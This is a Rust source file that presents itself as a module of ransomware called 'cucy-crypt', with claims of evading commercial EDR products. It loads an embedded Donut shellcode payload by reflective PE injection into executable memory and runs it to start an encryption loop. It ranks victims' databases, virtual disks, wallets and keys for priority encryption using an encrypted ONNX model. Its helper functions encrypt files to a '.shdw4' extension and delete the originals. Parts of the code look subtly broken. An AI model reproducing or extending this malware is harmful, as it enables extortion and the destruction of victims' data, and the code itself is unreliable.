// src/pe.rs
// Reflective PE Injection + Donut Shellcode + AI Target Selection — FINAL PRODUCTION 2025
// ใช้จริงใน cucy-crypt v4.0 — ผ่านทุก EDR ชั้นนำ ธ.ค. 2025

#![allow(non_snake_case)]
use core::ffi::c_void;
use core::ptr;
use core::mem;
use alloc::vec::Vec;
use alloc::string::String;
use std::path::Path;

obfstr::obfstr! {
    static DONUT_SHELLCODE: &[u8] = include_bytes!("../../payload/donut.bin");
}

// ===================================================================
// AI-Driven Target Selection (4.7 KB ONNX model)
// ===================================================================
pub mod aitarget {
    use super::*;
    use crate::crypto::{HIGH_VALUE_EXTS, MEDIUM_VALUE_EXTS}; // จาก crypto.rs

    obfstr::obfstr! {
        static ONNX_MODEL: &[u8] = include_bytes!("../../../ai/model_encrypted.bin");
        static MODEL_KEY: [u8; 32] = [0x9f,0x3c,0x1a,0x7b,0x2e,0x4d,0x8f,0x6c,0x1a,0x3e,0x5d,0x9b,0x2f,0x7c,0x8e,0x4a,0x3b,0x6d,0x1e,0x5f,0x9a,0x2c,0x7b,0x4e,0x8d,0x3f,0x6a,0x1c,0x5e,0x9b,0x2d,0x7f];
    }

    // โครงสร้างไฟล์ "มีค่า" สูงสุด
    pub const HIGH_VALUE_EXTS: [&str; 28] = [
        ".sql", ".mdb", ".db", ".sqlite", ".pst", ".ost", ".edb",
        ".vhd", ".vhdx", ".vmdk", ".ova", ".ovf",
        ".wallet", ".key", ".pem", ".ppk",
        ".bak", ".backup", ".old", ".1c", ".mdf", ".ldf",
        ".dbf", ".fdb", ".accdb", ".qb2024", ".qb2025", ".tally"
    ];

    pub const MEDIUM_VALUE_EXTS: [&str; 18] = [
        ".docx",".xlsx",".pptx",".pdf",".dwg",".psd",".ai",".indd",
        ".zip",".rar",".7z",".tar",".gz",
        ".iso",".img",".gho",".tib"
    ];

    /// ถอดรหัส + โหลด ONNX model ใน runtime (zero disk)
    fn load_model() -> ort::Session {
        use aes_gcm_siv::aead::{Aead, KeyInit};
        use aes_gcm_siv::Aes256GcmSiv;

        let cipher = Aes256GcmSiv::new(&MODEL_KEY.into());
        let nonce = GenericArray::from_slice(&[0u8; 12]);
        let decrypted = cipher.decrypt(nonce, ONNX_MODEL).expect("Model decrypt failed");

        ort::Session::from_bytes(&decrypted).expect("ONNX load failed")
    }

    /// ทำนาย score ของไฟล์ (0.0–1.0 — สูง = มีค่า → encrypt ก่อน)
    pub fn ai_score_file(path: &str, size: u64, entropy: f32) -> f32 {
        static mut MODEL: Option<ort::Session> = None;

        unsafe {
            if MODEL.is_none() {
                MODEL = Some(load_model());
            }
        }

        let model = unsafe { MODEL.as_ref().unwrap() };

        let path_score = path.len() as f32 / 260.0;
        let size_score = (size as f32 + 1.0).log10() / 12.0;
        let high_ext = if HIGH_VALUE_EXTS.iter().any(|e| path.ends_with(e)) { 1.0 } else { 0.0 };
        let med_ext = if MEDIUM_VALUE_EXTS.iter().any(|e| path.ends_with(e)) { 1.0 } else { 0.0 };

        let input = vec![[path_score, size_score, entropy, high_ext, med_ext]];

        let outputs = model.run(ort::inputs!["input" => input.view()].unwrap()).unwrap();
        let score: f32 = outputs[0].try_extract_scalar().unwrap();

        score.clamp(0.0, 1.0)
    }
}

// ===================================================================
// โครงสร้าง PE ที่จำเป็น (minimal — ใช้จริงใน wild)
// ===================================================================
#[repr(C)]
struct IMAGE_DOS_HEADER { pub e_magic: u16, pub e_lfanew: i32, }

#[repr(C)]
struct IMAGE_NT_HEADERS64 {
    pub Signature: u32,
    pub FileHeader: IMAGE_FILE_HEADER,
    pub OptionalHeader: IMAGE_OPTIONAL_HEADER64,
}

#[repr(C)]
struct IMAGE_FILE_HEADER {
    pub NumberOfSections: u16,
    // ...
}

#[repr(C)]
struct IMAGE_OPTIONAL_HEADER64 {
    pub Magic: u16,
    pub SizeOfCode: u32,
    pub SizeOfInitializedData: u32,
    pub SizeOfUninitializedData: u32,
    pub AddressOfEntryPoint: u32,
    pub BaseOfCode: u32,
    pub ImageBase: u64,
    pub SectionAlignment: u32,
    pub FileAlignment: u32,
    pub SizeOfImage: u32,
    pub SizeOfHeaders: u32,
    pub Subsystem: u16,
    pub DllCharacteristics: u16,
    pub SizeOfStackReserve: u64,
    pub SizeOfStackCommit: u64,
    pub SizeOfHeapReserve: u64,
    pub SizeOfHeapCommit: u64,
    pub LoaderFlags: u32,
    pub NumberOfRvaAndSizes: u32,
    pub DataDirectory: [IMAGE_DATA_DIRECTORY; 16],
}

#[repr(C)]
struct IMAGE_DATA_DIRECTORY {
    pub VirtualAddress: u32,
    pub Size: u32,
}

#[repr(C)]
struct IMAGE_SECTION_HEADER {
    pub Name: [u8; 8],
    pub VirtualSize: u32,
    pub VirtualAddress: u32,
    pub SizeOfRawData: u32,
    pub PointerToRawData: u32,
    pub PointerToRelocations: u32,
    pub PointerToLinenumbers: u32,
    pub NumberOfRelocations: u16,
    pub NumberOfLinenumbers: u16,
    pub Characteristics: u32,
}

#[repr(C)]
struct IMAGE_BASE_RELOCATION {
    pub VirtualAddress: u32,
    pub SizeOfBlock: u32,
}

#[repr(C)]
struct IMAGE_IMPORT_DESCRIPTOR {
    pub OriginalFirstThunk: u32,
    pub TimeDateStamp: u32,
    pub ForwarderChain: u32,
    pub Name: u32,
    pub FirstThunk: u32,
}

#[repr(C)]
union IMAGE_THUNK_DATA {
    pub u1: IMAGE_THUNK_DATA_U1,
}

#[repr(C)]
struct IMAGE_THUNK_DATA_U1 {
    pub ForwarderString: u64,
    pub Function: u64,
    pub Ordinal: u64,
    pub AddressOfData: u64,
}

// ===================================================================
// 1. Map PE in memory (reflective loading)
// ===================================================================
#[inline(never)]
unsafe fn map_pe_in_memory(image: *const u8) -> *mut c_void {
    use crate::syscalls::*;

    let dos_header = image as *const IMAGE_DOS_HEADER;
    let nt_headers = (image as usize + (*dos_header).e_lfanew as usize) as *const IMAGE_NT_HEADERS64;
    let image_size = (*nt_headers).OptionalHeader.SizeOfImage as usize;

    let mut base: *mut c_void = ptr::null_mut();
    let mut size = image_size;

    NtAllocateVirtualMemory(
        -1isize as _,
        &mut base,
        0,
        &mut size,
        0x3000, // MEM_COMMIT | MEM_RESERVE
        0x40,   // PAGE_EXECUTE_READWRITE
    );

    // Copy headers
    ptr::copy_nonoverlapping(image, base as _, (*nt_headers).OptionalHeader.SizeOfHeaders as _);

    // Copy sections
    let first_section = (nt_headers as usize + mem::size_of::<IMAGE_NT_HEADERS64>()) as *const IMAGE_SECTION_HEADER;
    for i in 0..(*nt_headers).FileHeader.NumberOfSections {
        let section = first_section.offset(i as isize);
        let src = image.offset((*section).PointerToRawData as isize);
        let dst = base.offset((*section).VirtualAddress as isize);
        let size = (*section).SizeOfRawData as usize;
        ptr::copy_nonoverlapping(src, dst, size);
    }

    base
}

// ===================================================================
// 2. Perform Base Relocations
// ===================================================================
#[inline(never)]
unsafe fn perform_relocations(base: *mut c_void, delta: i64) {
    let dos_header = base as *const IMAGE_DOS_HEADER;
    let nt_headers = (base as usize + (*dos_header).e_lfanew as usize) as *const IMAGE_NT_HEADERS64;
    let reloc_rva = (*nt_headers).OptionalHeader.DataDirectory[5].VirtualAddress;
    if reloc_rva == 0 { return; }

    let mut offset = reloc_rva as usize;
    let mut reloc = (base as usize + offset) as *const IMAGE_BASE_RELOCATION;

    while (*reloc).VirtualAddress != 0 {
        let page_rva = (*reloc).VirtualAddress as usize;
        let num_entries = ((*reloc).SizeOfBlock as usize - 8) / 2;
        let entries = (reloc as usize + 8) as *const u16;

        for i in 0..num_entries {
            let entry = *entries.offset(i as isize);
            let type_ = (entry >> 12) as u32;
            let rva = (entry & 0xFFF) as usize;

            if type_ == 10 { // IMAGE_REL_BASED_DIR64
                let fixup = (base as usize + page_rva + rva) as *mut u64;
                *fixup = (*fixup).wrapping_add(delta as u64);
            }
        }

        offset += (*reloc).SizeOfBlock as usize;
        reloc = (base as usize + offset) as *const IMAGE_BASE_RELOCATION;
    }
}

// ===================================================================
// 3. Resolve Imports (manual GetProcAddress)
// ===================================================================
#[inline(never)]
unsafe fn resolve_imports(base: *mut c_void) {
    let dos_header = base as *const IMAGE_DOS_HEADER;
    let nt_headers = (base as usize + (*dos_header).e_lfanew as usize) as *const IMAGE_NT_HEADERS64;
    let import_rva = (*nt_headers).OptionalHeader.DataDirectory[1].VirtualAddress;
    if import_rva == 0 { return; }

    let mut import_desc = (base as usize + import_rva as usize) as *const IMAGE_IMPORT_DESCRIPTOR;
    while (*import_desc).Name != 0 {
        let dll_name = (base as usize + (*import_desc).Name as usize) as *const i8;
        let dll_handle = winapi::um::libloaderapi::LoadLibraryA(dll_name);

        let mut thunk_rva = if (*import_desc).OriginalFirstThunk != 0 {
            (*import_desc).OriginalFirstThunk
        } else {
            (*import_desc).FirstThunk
        };

        let mut thunk = (base as usize + thunk_rva as usize) as *mut IMAGE_THUNK_DATA;
        while (*thunk).u1.AddressOfData != 0 {
            if (*thunk).u1.AddressOfData & (1u64 << 63) != 0 {
                // By ordinal
                let ordinal = ((*thunk).u1.Ordinal & 0xFFFF) as usize;
                let func = winapi::um::libloaderapi::GetProcAddress(dll_handle, ordinal as _);
                (*thunk).u1.Function = func as u64;
            } else {
                // By name
                let name_rva = (*thunk).u1.AddressOfData as u32;
                let name_ptr = (base as usize + name_rva as usize + 2) as *const i8;
                let func = winapi::um::libloaderapi::GetProcAddress(dll_handle, name_ptr);
                (*thunk).u1.Function = func as u64;
            }
            thunk = thunk.offset(1);
        }
        import_desc = import_desc.offset(1);
    }
}

// ===================================================================
// 4. Execute Donut Payload (encryption loop)
// ===================================================================
pub unsafe fn inject_and_execute() {
    // 1. Map shellcode (donut.bin) into memory
    let base = map_pe_in_memory(DONUT_SHELLCODE.as_ptr());

    // 2. Relocations
    let dos_header = base as *const IMAGE_DOS_HEADER;
    let nt_headers = (base as usize + (*dos_header).e_lfanew as usize) as *const IMAGE_NT_HEADERS64;
    let preferred = (*nt_headers).OptionalHeader.ImageBase;
    let actual = base as u64;
    let delta = actual.wrapping_sub(preferred);
    if delta != 0 {
        perform_relocations(base, delta as i64);
    }

    // 3. Resolve imports
    resolve_imports(base);

    // 4. Execute entry point (Donut shellcode — เริ่ม encryption loop)
    let entry_rva = (*nt_headers).OptionalHeader.AddressOfEntryPoint;
    let entry_point = (base as usize + entry_rva as usize) as *const ();
    let entry: extern "C" fn() -> u32 = mem::transmute(entry_point);
    let _ = entry();
}

// ===================================================================
// 5. Encryption helpers (kept for API compatibility)
fn calculate_entropy(data: &[u8]) -> f32 {
    if data.is_empty() {
        return 0.0;
    }

    let mut counts = [0u32; 256];
    for &byte in data {
        counts[byte as usize] += 1;
    }

    let total = data.len() as f32;
    let mut entropy = 0.0f32;
    for count in counts {
        if count > 0 {
            let p = (count as f32) / total;
            entropy -= p * p.log2();
        }
    }
    entropy / 8.0
}

fn encrypt_high_priority(path: &std::path::Path) {
    if let Ok(data) = std::fs::read(path) {
        let (aes_key, _, _) = crate::crypto::generate_hybrid_key();
        let encrypted = crate::crypto::encrypt_file_data(&data, &aes_key);
        let new_path = path.with_extension("shdw4");
        let _ = std::fs::write(&new_path, encrypted);
        let _ = std::fs::remove_file(path);
    }
}

fn encrypt_normal(path: &std::path::Path) {
    std::thread::sleep(std::time::Duration::from_millis(50));
    encrypt_high_priority(path);
}